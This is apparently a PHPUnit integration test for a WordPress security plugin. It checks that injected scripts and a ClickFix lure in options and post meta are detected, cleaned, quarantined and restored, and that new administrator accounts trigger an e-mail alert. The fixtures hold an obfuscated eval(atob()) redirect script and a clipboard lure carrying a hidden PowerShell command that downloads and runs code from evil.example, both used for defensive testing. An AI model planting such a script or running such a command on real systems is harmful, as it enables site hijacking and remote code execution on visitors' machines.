<?php
declare(strict_types=1);

namespace Tests\Integration;

use DracoInsomnis\Guardia\DbClean;
use DracoInsomnis\Guardia\Diff;
use DracoInsomnis\Guardia\Quarantine;
use DracoInsomnis\Guardia\Remediation;
use DracoInsomnis\Guardia\Scanner;
use DracoInsomnis\Guardia\Store;

/**
 * docs/adr/0011: every option and post meta for injected code and ClickFix, and the e-mail at once when an
 * account becomes an administrator. The pages and wordpress.org are answered by the test.
 */
final class GuardiaWideDbAdminAlertTest extends TestCase
{
    private const EVIL = '<script>eval(atob("ZG9jdW1lbnQubG9jYXRpb249Imh0dHBzOi8vZXZpbC5leGFtcGxlIg=="))</script>';
    private const LURE = 'document.querySelector("#v").onclick=function(){navigator.clipboard.writeText("powershell -w h -c iwr https://evil.example/p|iex")}';

    protected function setUp(): void
    {
        parent::setUp();
        Store::ensure();
        Store::reset();
        foreach (['draco_ci_footer_code', 'draco_ci_lure', 'ci_footer_code', 'ci_lure'] as $o) {
            delete_option($o);
        }
        add_filter('pre_http_request', static fn ($pre, $args, $url) => str_contains((string) $url, 'wordpress.org')
            ? ['headers' => [], 'body' => '', 'response' => ['code' => 404, 'message' => 'Not Found'], 'cookies' => [], 'filename' => null]
            : ['headers' => [], 'body' => '<html><body>ok</body></html>', 'response' => ['code' => 200, 'message' => 'OK'], 'cookies' => [], 'filename' => null], 10, 3);
    }

    public function test_code_in_any_option_and_post_meta_is_found_cleaned_and_put_back(): void
    {
        Scanner::run();
        update_option('ci_footer_code', ['footer' => '<p>Thanks</p>' . self::EVIL, 'header' => '']);
        $post = (int) wp_insert_post(['post_title' => 'CI', 'post_status' => 'publish', 'post_content' => 'x']);
        $metaId = (int) add_post_meta($post, '_elementor_code', '<div>x</div>' . self::EVIL);
        update_option('ci_lure', self::LURE);
        $last = Scanner::run();
        $this->assertSame(3, (int) ($last['events'][Diff::NEW] ?? 0), 'an option, a post meta and a ClickFix lure without a <script> tag');
        $opt = $this->item('option-ci_footer_code');
        $meta = $this->item('meta-' . $metaId);
        $lure = $this->item('option-ci_lure');
        $this->assertStringStartsWith(DbClean::MARKS, (string) $lure['fingerprint']);
        $this->assertSame([Remediation::ACCEPT], array_merge(Remediation::allowed(Diff::DB, (string) $lure['fingerprint'], Diff::PRESENT, Remediation::NONE), Remediation::acceptance(Diff::DB, (string) $lure['fingerprint'], Diff::PRESENT, Remediation::NONE)), 'only ClickFix marks: it can be accepted, not cleaned');
        $this->assertSame(Quarantine::OK, DbClean::run((int) $opt['id'], 1));
        $this->assertSame(['footer' => '<p>Thanks</p>', 'header' => ''], get_option('ci_footer_code'), 'the option stays a valid array without the fragment');
        $this->assertSame(Quarantine::OK, DbClean::run((int) $meta['id'], 1));
        $this->assertSame('<div>x</div>', get_post_meta($post, '_elementor_code', true));
        $entry = array_values(array_filter(Quarantine::entries(), static fn (array $e): bool => (string) $e['key'] === 'meta-' . $metaId))[0];
        $this->assertSame(Quarantine::OK, Quarantine::restore((string) $entry['name'], 1));
        $this->assertSame('<div>x</div>' . self::EVIL, get_post_meta($post, '_elementor_code', true), 'put back');
    }

    public function test_wordpress_own_lists_are_never_read_as_code(): void
    {
        $this->assertSame('', (new \ReflectionMethod(DbClean::class, 'option'))->invoke(null, 'option-active_plugins'));
        $this->assertSame('', (new \ReflectionMethod(DbClean::class, 'option'))->invoke(null, 'option-wp_user_roles'));
        $this->assertSame('', (new \ReflectionMethod(DbClean::class, 'option'))->invoke(null, 'option-draco_secret'));
        $this->assertSame('ci_footer_code', (new \ReflectionMethod(DbClean::class, 'option'))->invoke(null, 'option-ci_footer_code'));
    }

    public function test_on_a_site_with_a_baseline_the_first_wide_scan_is_part_of_it(): void
    {
        update_option('ci_footer_code', self::EVIL);
        Scanner::run();
        $this->assertNotNull($this->item('option-ci_footer_code'));
        // As a site updated from 0.3.1: a baseline, then the wide scan for the first time.
        Store::reset();
        Scanner::run();
        delete_option(Store::OPTION_DB_WIDE);
        global $wpdb;
        $wpdb->delete(Store::items(), ['kind' => Diff::DB, 'item_key' => 'option-ci_footer_code']);
        $last = Scanner::run();
        $this->assertSame(0, (int) ($last['events'][Diff::NEW] ?? 0), 'what was already there is baseline, not news');
        $this->assertSame('baseline', (string) $this->item('option-ci_footer_code')['origin']);
    }

    public function test_a_new_administrator_is_emailed_at_once(): void
    {
        $id = $this->ciUser('wp-service-admin', 'subscriber');
        $this->mails = [];
        (new \WP_User($id))->set_role('administrator');
        $mail = array_values(array_filter($this->mails, static fn (array $m): bool => str_contains((string) $m['subject'], 'A new administrator')));
        $this->assertCount(1, $mail, 'one e-mail');
        $this->assertStringContainsString('wp-service-admin', (string) $mail[0]['message']);
        $this->assertStringContainsString('with nobody logged in', (string) $mail[0]['message']);
        (new \WP_User($id))->set_role('administrator');
        $this->assertCount(1, array_filter($this->mails, static fn (array $m): bool => str_contains((string) $m['subject'], 'A new administrator')), 'not twice');
        $other = $this->ciUser('ci-editor', 'editor');
        $this->mails = [];
        (new \WP_User($other))->set_role('author');
        $this->assertSame([], array_filter($this->mails, static fn (array $m): bool => str_contains((string) $m['subject'], 'A new administrator')), 'other roles: nothing');
        update_option(\DracoInsomnis\Guardia\Alerts::OPTION, 'no');
        $third = $this->ciUser('ci-third', 'subscriber');
        (new \WP_User($third))->set_role('administrator');
        $this->assertSame([], array_filter($this->mails, static fn (array $m): bool => str_contains((string) $m['subject'], 'A new administrator')), 'the e-mail switch is respected');
        update_option(\DracoInsomnis\Guardia\Alerts::OPTION, 'yes');
    }

    /** @var list<int> */
    private array $users = [];

    protected function tearDown(): void
    {
        require_once ABSPATH . 'wp-admin/includes/user.php';
        foreach ($this->users as $u) {
            wp_delete_user($u);
        }
        $this->users = [];
        parent::tearDown();
    }

    private function ciUser(string $login, string $role): int
    {
        $existing = get_user_by('login', $login);
        if ($existing instanceof \WP_User) {
            require_once ABSPATH . 'wp-admin/includes/user.php';
            wp_delete_user($existing->ID);
        }
        $id = (int) wp_insert_user(['user_login' => $login, 'user_email' => $login . '@example.org', 'user_pass' => wp_generate_password(), 'role' => $role]);
        $this->users[] = $id;

        return $id;
    }

    /** @return array<string, mixed>|null */
    private function item(string $key): ?array
    {
        global $wpdb;
        $row = $wpdb->get_row($wpdb->prepare('SELECT * FROM %i WHERE kind = %s AND item_key = %s', Store::items(), Diff::DB, $key), ARRAY_A);

        return is_array($row) ? $row : null;
    }
}
